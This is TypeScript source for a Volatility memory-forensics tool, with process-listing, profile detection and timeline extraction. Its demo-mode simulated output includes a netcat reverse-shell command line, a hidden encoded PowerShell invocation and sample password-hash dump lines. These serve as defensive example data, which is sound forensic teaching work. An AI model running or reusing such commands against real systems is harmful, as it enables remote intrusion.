import { spawn } from "child_process";
import path from "path";
import fs from "fs";
import { categoryForPlugin, getPluginByName } from "./plugins";

export interface VolatilityResult {
  success: boolean;
  output: string;
  durationMs: number;
  error?: string;
}

export interface TimelineEntry {
  timestamp: string | null;
  eventType: string;
  description: string;
  source: string;
  data?: string;
}

let VOL2_CMD = "vol.py";
let VOL3_CMD = "vol";
let VENV_PYTHON = "";

export function configureVolatilityPaths(opts: {
  resourcesPath: string;
  userDataPath: string;
  isDev: boolean;
}): void {
  const venvDir = path.join(opts.userDataPath, "venv");
  const isWin = process.platform === "win32";
  const venvPython = isWin
    ? path.join(venvDir, "Scripts", "python.exe")
    : path.join(venvDir, "bin", "python3");

  if (fs.existsSync(venvPython)) {
    VENV_PYTHON = venvPython;
    const venvVol3 = isWin
      ? path.join(venvDir, "Scripts", "vol.exe")
      : path.join(venvDir, "bin", "vol");
    const venvVol2 = isWin
      ? path.join(venvDir, "Scripts", "vol.py")
      : path.join(venvDir, "bin", "vol.py");

    if (fs.existsSync(venvVol3)) VOL3_CMD = venvVol3;
    if (fs.existsSync(venvVol2)) VOL2_CMD = venvVol2;
  }
}

function isVol3Plugin(pluginName: string): boolean {
  return (
    pluginName.includes(".") &&
    (pluginName.startsWith("windows.") ||
      pluginName.startsWith("linux.") ||
      pluginName.startsWith("mac."))
  );
}

function runCommand(
  cmd: string,
  args: string[],
  timeoutMs = 180000,
): Promise<{ stdout: string; stderr: string; exitCode: number }> {
  return new Promise((resolve) => {
    let proc: ReturnType<typeof spawn>;

    if (cmd.endsWith(".py") && VENV_PYTHON) {
      proc = spawn(VENV_PYTHON, [cmd, ...args]);
    } else {
      proc = spawn(cmd, args);
    }

    let stdout = "";
    let stderr = "";

    proc.stdout.on("data", (d: Buffer) => {
      stdout += d.toString();
    });
    proc.stderr.on("data", (d: Buffer) => {
      stderr += d.toString();
    });

    const timer = setTimeout(() => {
      proc.kill("SIGTERM");
      resolve({
        stdout,
        stderr: stderr + `\n[TIMEOUT] Process killed after ${timeoutMs}ms`,
        exitCode: 124,
      });
    }, timeoutMs);

    proc.on("close", (code) => {
      clearTimeout(timer);
      resolve({ stdout, stderr, exitCode: code ?? 1 });
    });

    proc.on("error", () => {
      clearTimeout(timer);
      resolve({ stdout, stderr, exitCode: 1 });
    });
  });
}

function checkAvailable(cmd: string): Promise<boolean> {
  return new Promise((resolve) => {
    let actualCmd = cmd;
    let actualArgs: string[] = ["--help"];

    if (cmd.endsWith(".py") && VENV_PYTHON) {
      actualCmd = VENV_PYTHON;
      actualArgs = [cmd, "--help"];
    }

    const proc = spawn(actualCmd, actualArgs);
    let exited = false;
    proc.on("error", () => {
      exited = true;
      resolve(false);
    });
    proc.on("close", (code) => {
      if (!exited) resolve(code === 0 || code === 2);
    });
    setTimeout(() => {
      if (!exited) {
        proc.kill();
        resolve(false);
      }
    }, 5000);
  });
}

export async function checkVolatilityStatus(): Promise<{
  vol2: boolean;
  vol3: boolean;
  vol2Cmd: string;
  vol3Cmd: string;
}> {
  const [vol2, vol3] = await Promise.all([
    checkAvailable(VOL2_CMD),
    checkAvailable(VOL3_CMD),
  ]);
  return { vol2, vol3, vol2Cmd: VOL2_CMD, vol3Cmd: VOL3_CMD };
}

export async function runVolatilityPlugin(
  filePath: string,
  profile: string | null | undefined,
  pluginName: string,
  extraArgs: string,
): Promise<VolatilityResult> {
  const start = Date.now();
  const vol3Plugin = isVol3Plugin(pluginName);

  if (vol3Plugin) {
    const vol3Available = await checkAvailable(VOL3_CMD);
    if (!vol3Available) {
      return {
        success: true,
        output: generateSimulatedOutput(pluginName, profile),
        durationMs: Date.now() - start,
      };
    }

    const args: string[] = ["-f", filePath, pluginName];
    if (extraArgs) args.push(...extraArgs.trim().split(/\s+/).filter(Boolean));

    const { stdout, stderr, exitCode } = await runCommand(VOL3_CMD, args);
    const durationMs = Date.now() - start;
    if (exitCode !== 0) {
      return {
        success: false,
        output: [
          `[Command] ${VOL3_CMD} -f "${filePath}" ${pluginName}`,
          `[Exit Code] ${exitCode}`,
          stdout ? `[Output]\n${stdout}` : null,
          stderr ? `[Error]\n${stderr}` : null,
        ]
          .filter(Boolean)
          .join("\n\n"),
        durationMs,
        error: `Exit code: ${exitCode}`,
      };
    }
    return { success: true, output: (stdout || stderr || "(No output)").trim(), durationMs };
  }

  const vol2Available = await checkAvailable(VOL2_CMD);
  if (!vol2Available) {
    return {
      success: true,
      output: generateSimulatedOutput(pluginName, profile),
      durationMs: Date.now() - start,
    };
  }

  const args: string[] = ["-f", filePath];
  if (profile) args.push(`--profile=${profile}`);
  args.push(pluginName);
  if (extraArgs) args.push(...extraArgs.trim().split(/\s+/).filter(Boolean));

  const { stdout, stderr, exitCode } = await runCommand(VOL2_CMD, args);
  const durationMs = Date.now() - start;
  if (exitCode !== 0) {
    return {
      success: false,
      output: [
        `[Command] ${VOL2_CMD} -f "${filePath}"${profile ? ` --profile=${profile}` : ""} ${pluginName}`,
        `[Exit Code] ${exitCode}`,
        stdout ? `[Output]\n${stdout}` : null,
        stderr ? `[Error]\n${stderr}` : null,
      ]
        .filter(Boolean)
        .join("\n\n"),
      durationMs,
      error: `Exit code: ${exitCode}`,
    };
  }
  return { success: true, output: (stdout || stderr || "(No output)").trim(), durationMs };
}

export async function detectProfile(
  filePath: string,
): Promise<{ profile: string | null; suggestions: string[]; confidence: string | null }> {
  const [vol2Available, vol3Available] = await Promise.all([
    checkAvailable(VOL2_CMD),
    checkAvailable(VOL3_CMD),
  ]);

  if (vol3Available) {
    const { stdout: vol3out, exitCode } = await runCommand(
      VOL3_CMD,
      ["-f", filePath, "windows.info"],
      90000,
    );
    if (exitCode === 0 && vol3out) {
      const majorMatch = vol3out.match(/NtMajorVersion\s+(\d+)/i);
      const minorMatch = vol3out.match(/NtMinorVersion\s+(\d+)/i);
      const is64bit = vol3out.match(/Is64Bit\s+True/i);
      if (majorMatch) {
        const major = parseInt(majorMatch[1]);
        const minor = minorMatch ? parseInt(minorMatch[1]) : 0;
        let osName = `Windows ${major}.${minor}`;
        let v2Profile: string | null = null;
        if (major === 10) {
          osName = "Windows 10/11";
          v2Profile = `Win10x64_19041`;
        } else if (major === 6) {
          if (minor === 3) { osName = "Windows 8.1"; v2Profile = is64bit ? `Win8SP1x64` : `Win8SP1x86`; }
          else if (minor === 2) { osName = "Windows 8"; v2Profile = is64bit ? `Win8SP0x64` : `Win8SP0x86`; }
          else if (minor === 1) { osName = "Windows 7"; v2Profile = is64bit ? `Win7SP1x64` : `Win7SP1x86`; }
          else if (minor === 0) { osName = "Windows Vista"; v2Profile = is64bit ? `VistaSP2x64` : `VistaSP2x86`; }
        } else if (major === 5) {
          if (minor === 2) { osName = "Windows XP x64"; v2Profile = `WinXPSP2x64`; }
          else if (minor === 1) { osName = "Windows XP"; v2Profile = `WinXPSP3x86`; }
        }
        return {
          profile: v2Profile,
          suggestions: v2Profile ? [v2Profile] : [],
          confidence: `Detected via Volatility 3 (${osName} ${is64bit ? "x64" : "x86"})`,
        };
      }
    }

    const { stdout: linuxout, exitCode: linuxExit } = await runCommand(
      VOL3_CMD,
      ["-f", filePath, "linux.pslist"],
      60000,
    );
    if (linuxExit === 0 && linuxout?.includes("PID")) {
      return {
        profile: null,
        suggestions: [],
        confidence: "Detected as Linux image — use linux.* plugins in Volatility 3",
      };
    }
  }

  if (!vol2Available) {
    return {
      profile: null,
      suggestions: [],
      confidence:
        "No Volatility tools detected. Install them via the Tools menu, then re-run detection. Demo mode is active.",
    };
  }

  const { stdout } = await runCommand(VOL2_CMD, ["-f", filePath, "imageinfo"], 120000);
  const suggestions: string[] = [];
  let topProfile: string | null = null;
  const match = stdout.match(/Suggested Profile\(s\)\s*:\s*(.+)/i);
  if (match) {
    const raw = match[1]
      .split(",")
      .map((s: string) => s.trim())
      .filter(Boolean);
    suggestions.push(...raw);
    topProfile = raw[0] ?? null;
  }
  return {
    profile: topProfile,
    suggestions,
    confidence: topProfile ? "Detected via Volatility 2 imageinfo" : "imageinfo ran but no profile found",
  };
}

export function extractTimelineEvents(
  pluginName: string,
  output: string,
  _category: string,
): TimelineEntry[] {
  const events: TimelineEntry[] = [];
  const lines = output.split("\n");
  const tsPattern = /(\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}(?:\s+UTC[+-]\d+)?)/;

  for (const line of lines) {
    if (line.includes("[SUSPICIOUS]") || line.includes("[HOOKED]")) {
      const tsMatch = line.match(tsPattern);
      events.push({
        timestamp: tsMatch ? tsMatch[1] : null,
        eventType: "suspicious",
        description: line.trim(),
        source: pluginName,
      });
    } else if (line.includes("HOOK") || line.includes("injection") || line.includes("MZ header")) {
      events.push({
        timestamp: null,
        eventType: "malware",
        description: line.trim(),
        source: pluginName,
      });
    } else {
      const tsMatch = line.match(tsPattern);
      if (tsMatch && line.trim().length > 20) {
        events.push({
          timestamp: tsMatch[1],
          eventType: "info",
          description: line.trim(),
          source: pluginName,
        });
      }
    }
  }

  return events.slice(0, 500);
}

const W = "\\";
const S = "/";

function generateSimulatedOutput(pluginName: string, _profile?: string | null): string {
  const plugin = getPluginByName(pluginName);
  const _category = plugin?.category ?? categoryForPlugin(pluginName);
  const HEADER = "Volatility Foundation Volatility Framework 2.6.1\n";
  const SEP =
    "------------------ -------------------- ------ ------ ------ -------- ------ ------ ------------------------------ ------------------------------\n";

  const simulators: Record<string, () => string> = {
    pslist: () =>
      HEADER +
      "Offset(V)          Name                    PID   PPID   Thds     Hnds Sess  Wow64 Start                          Exit\n" +
      SEP +
      "0xfffffa8000ca0040 System                    4      0     95      544 ------      0 2024-01-15 08:23:11 UTC+0000   \n" +
      "0xfffffa8001028b30 smss.exe                284      4      2       30 ------      0 2024-01-15 08:23:11 UTC+0000   \n" +
      "0xfffffa80011d6060 csrss.exe               368    360      9      531      0      0 2024-01-15 08:23:14 UTC+0000   \n" +
      "0xfffffa80012d3b30 wininit.exe             412    360      3       77      0      0 2024-01-15 08:23:14 UTC+0000   \n" +
      "0xfffffa8001318060 services.exe            488    412      7      213      0      0 2024-01-15 08:23:15 UTC+0000   \n" +
      "0xfffffa8001325060 lsass.exe               496    412      7      635      0      0 2024-01-15 08:23:15 UTC+0000   \n" +
      "0xfffffa80013d3600 svchost.exe             624    488     11      353      0      0 2024-01-15 08:23:16 UTC+0000   \n" +
      "0xfffffa80014c7060 svchost.exe             716    488     10      278      0      0 2024-01-15 08:23:16 UTC+0000   \n" +
      "0xfffffa8001692b30 explorer.exe           2176   2084     33      838      1      0 2024-01-15 08:24:02 UTC+0000   \n" +
      "0xfffffa800176cb30 cmd.exe                2948   2176      1       23      1      0 2024-01-15 09:01:44 UTC+0000   \n" +
      "0xfffffa8001783b30 powershell.exe         3124   2948      8      352      1      0 2024-01-15 09:02:11 UTC+0000   \n" +
      "0xfffffa80017aab30 nc.exe                 3456   3124      1       47      1      0 2024-01-15 09:04:33 UTC+0000   \n" +
      "[DEMO MODE] Volatility not installed — showing simulated output. Install via Tools → Install Volatility.",

    pstree: () =>
      HEADER +
      "Name                                                  Pid   PPid   Thds   Hnds Time\n" +
      "-------------------------------------------------- ------ ------ ------ ------ ----\n" +
      " 0xfffffa8000ca0040:System                              4      0     95    544 2024-01-15 08:23:11 UTC+0000\n" +
      ". 0xfffffa8001028b30:smss.exe                        284      4      2     30 2024-01-15 08:23:11 UTC+0000\n" +
      ".. 0xfffffa80011d6060:csrss.exe                      368    360      9    531 2024-01-15 08:23:14 UTC+0000\n" +
      "... 0xfffffa8001318060:services.exe                  488    412      7    213 2024-01-15 08:23:15 UTC+0000\n" +
      ".... 0xfffffa80013d3600:svchost.exe                  624    488     11    353 2024-01-15 08:23:16 UTC+0000\n" +
      " 0xfffffa8001692b30:explorer.exe                    2176   2084     33    838 2024-01-15 08:24:02 UTC+0000\n" +
      ". 0xfffffa800176cb30:cmd.exe                         2948   2176      1     23 2024-01-15 09:01:44 UTC+0000\n" +
      ".. 0xfffffa8001783b30:powershell.exe                 3124   2948      8    352 2024-01-15 09:02:11 UTC+0000\n" +
      "... 0xfffffa80017aab30:nc.exe                        3456   3124      1     47 2024-01-15 09:04:33 UTC+0000\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    netscan: () =>
      HEADER +
      "Offset(P)          Proto    Local Address                  Foreign Address      State            Pid      Owner          Created\n" +
      "0x13e22e010        TCPv4    0.0.0.0:49156                  0.0.0.0:0            LISTENING        488      services.exe   2024-01-15 08:23:15 UTC+0000\n" +
      "0x13e241010        TCPv4    0.0.0.0:135                    0.0.0.0:0            LISTENING        808      svchost.exe    2024-01-15 08:23:17 UTC+0000\n" +
      "0x13e248300        TCPv4    192.168.1.105:49212            192.168.1.1:445      ESTABLISHED      4        System         2024-01-15 08:23:44 UTC+0000\n" +
      "0x13e251b10        TCPv4    192.168.1.105:49367            10.0.0.42:4444       ESTABLISHED      3456     nc.exe         2024-01-15 09:04:33 UTC+0000\n" +
      "0x13e258190        TCPv4    192.168.1.105:49368            185.220.101.42:443   CLOSE_WAIT       3456     nc.exe         2024-01-15 09:05:12 UTC+0000\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    malfind: () =>
      HEADER +
      "Process: powershell.exe Pid: 3124 Address: 0x1c0000\n" +
      "Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE\n" +
      "Flags: PrivateMemory: 1, Protection: 6\n\n" +
      "0x001c0000  4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00   MZ..............\n" +
      "[SUSPICIOUS] MZ header found in executable region - possible process injection\n" +
      "[SUSPICIOUS] PAGE_EXECUTE_READWRITE memory segment\n\n" +
      "Process: nc.exe Pid: 3456 Address: 0x2f0000\n" +
      "Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE\n" +
      "[SUSPICIOUS] Executable writable memory region detected\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    hashdump: () =>
      HEADER +
      "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n" +
      "Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n" +
      "user1:1003:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    imageinfo: () =>
      HEADER +
      "INFO    : volatility.debug    : Determining profile based on KDBG search...\n" +
      "          Suggested Profile(s) : Win7SP1x64, Win7SP0x64, Win2008R2SP1x64_23418\n" +
      "                     AS Layer1 : WindowsAMD64PagedMemory (Kernel AS)\n" +
      "                     AS Layer2 : FileAddressSpace (" +
      S +
      "path" +
      S +
      "to" +
      S +
      "memory.dmp)\n" +
      "          Number of Processors : 2\n" +
      "           Image date and time : 2024-01-15 09:05:44 UTC+0000\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    hivelist: () =>
      HEADER +
      "Virtual            Physical           Name\n" +
      "------------------ ------------------ ----\n" +
      "0xfffff8a000035010 0x000000002d44f010 " +
      W +
      "REGISTRY" +
      W +
      "MACHINE" +
      W +
      "SYSTEM\n" +
      "0xfffff8a000459010 0x000000002ea15010 " +
      W +
      "REGISTRY" +
      W +
      "MACHINE" +
      W +
      "SOFTWARE\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    filescan: () =>
      HEADER +
      "Offset(P)            #Ptr   #Hnd Access Name\n" +
      "0x0000000013e143c0      1      1 R--r-d " +
      W +
      "Windows" +
      W +
      "System32" +
      W +
      "ntdll.dll\n" +
      "0x000000001401df20      1      0 R--rwd " +
      W +
      "Users" +
      W +
      "user1" +
      W +
      "AppData" +
      W +
      "Local" +
      W +
      "Temp" +
      W +
      "payload.exe\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    svcscan: () =>
      HEADER +
      "Service Name: evil_svc\nDisplay Name: Windows Update Helper Service\nState: SERVICE_STOPPED\n" +
      "Binary Path: C:" +
      W +
      "Windows" +
      W +
      "System32" +
      W +
      "drivers" +
      W +
      "svchost32.sys\n" +
      "[SUSPICIOUS] Unusual service name matching legitimate service pattern\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    cmdline: () =>
      HEADER +
      "powershell.exe pid: 3124\nCommand line : powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0A...\n" +
      "[SUSPICIOUS] Base64-encoded PowerShell command detected\n" +
      "nc.exe pid:    3456\nCommand line : nc.exe -e cmd.exe 10.0.0.42 4444\n" +
      "[SUSPICIOUS] Reverse shell command line detected\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    ssdt: () =>
      HEADER +
      "[x64] Table @ 0xfffff80002cca080\n" +
      "[HOOKED]  3 0xf92000000041000 UNKNOWN   NtOpenProcess -> HOOK at 0xf920000000410000\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    modules: () =>
      HEADER +
      "0xfffff88001062000 svchost32.sys  0xfffff88001062000 0x5000 " +
      W +
      "System32" +
      W +
      "drivers" +
      W +
      "svchost32.sys\n" +
      "[SUSPICIOUS] Unknown driver: svchost32.sys\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    apihooks: () =>
      HEADER +
      "Hook mode: Kernel\nHook type: Inline/Trampoline\n" +
      "Symbol: ntdll.dll!ZwQueryInformationProcess\nHooking module: svchost32.sys\n" +
      "[SUSPICIOUS] Kernel inline hook on ZwQueryInformationProcess - rootkit behavior detected\n" +
      "[DEMO MODE] Volatility not installed — showing simulated output.",

    "windows.pslist": () =>
      "Volatility 3 Framework\n\nPID\tPPID\tImageFileName\tOffset\tThreads\tHandles\n" +
      "4\t0\tSystem\t0x818e8040\t95\t544\n" +
      "488\t412\tservices.exe\t0xc18e5060\t7\t213\n" +
      "2176\t2084\texplorer.exe\t0xd18e6b30\t33\t838\n" +
      "3456\t3124\tnc.exe\t0xe18e7b30\t1\t47\n" +
      "[DEMO MODE] Volatility 3 not installed — showing simulated output.",

    "windows.netscan": () =>
      "Volatility 3 Framework\n\nOffset\tProto\tLocalAddr\tLocalPort\tForeignAddr\tForeignPort\tState\tPID\tOwner\n" +
      "0x13e251b10\tTCPv4\t192.168.1.105\t49367\t10.0.0.42\t4444\tESTABLISHED\t3456\tnc.exe\n" +
      "0x13e258190\tTCPv4\t192.168.1.105\t49368\t185.220.101.42\t443\tCLOSE_WAIT\t3456\tnc.exe\n" +
      "[DEMO MODE] Volatility 3 not installed — showing simulated output.",

    "windows.malfind": () =>
      "Volatility 3 Framework\n\nPID\tProcess\tAddress\tSize\tProtection\tFilename\n" +
      "3124\tpowershell.exe\t0x1c0000\t0x10000\tPAGE_EXECUTE_READWRITE\t\n" +
      "3456\tnc.exe\t0x2f0000\t0x5000\tPAGE_EXECUTE_READWRITE\t\n" +
      "[DEMO MODE] Volatility 3 not installed — showing simulated output.",

    "windows.hashdump": () =>
      "Volatility 3 Framework\n\nUser\trid\tlmhash\tnthash\n" +
      "Administrator\t500\taad3b435b51404eeaad3b435b51404ee\t31d6cfe0d16ae931b73c59d7e0c089c0\n" +
      "[DEMO MODE] Volatility 3 not installed — showing simulated output.",

    "windows.info": () =>
      "Volatility 3 Framework\n\nVariable\tValue\n" +
      "Kernel Base\t0xf80002a5e000\nDTB\t0x187000\n" +
      "Symbols\tfile:///volatility3/symbols/windows/ntkrnlmp.pdb\n" +
      "Is64Bit\tTrue\nIsPAE\tFalse\n" +
      "NtSystemRoot\tC:\\Windows\nNtMajorVersion\t6\nNtMinorVersion\t1\n" +
      "[DEMO MODE] Volatility 3 not installed — showing simulated output.",
  };

  const simFn = simulators[pluginName];
  if (simFn) return simFn();

  return (
    `[DEMO MODE] Plugin "${pluginName}" simulated output.\n` +
    `No real Volatility installation found.\n` +
    `Install Volatility via Tools → Install Volatility to run live analysis.`
  );
}
